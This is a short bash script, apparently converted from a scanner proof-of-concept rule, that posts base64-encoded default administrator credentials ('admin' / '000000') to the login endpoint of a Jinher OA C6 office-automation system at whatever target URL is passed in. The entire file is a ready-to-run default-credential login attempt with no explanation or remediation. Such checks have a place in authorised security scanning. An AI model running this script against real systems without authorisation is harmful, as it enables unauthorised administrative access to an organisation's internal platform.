#!/bin/bash
# Converted from pocs\jinher-oa-c6-default-password.yml


echo "Using ./bin/httpie.exe to run rule jiner..."
./bin/httpie.exe POST "$1/c6/Jhsoft.Web.login/AjaxForLogin.aspx" "type=login&loginCode=YWRtaW4=&&pwd=MDAwMDAw&"
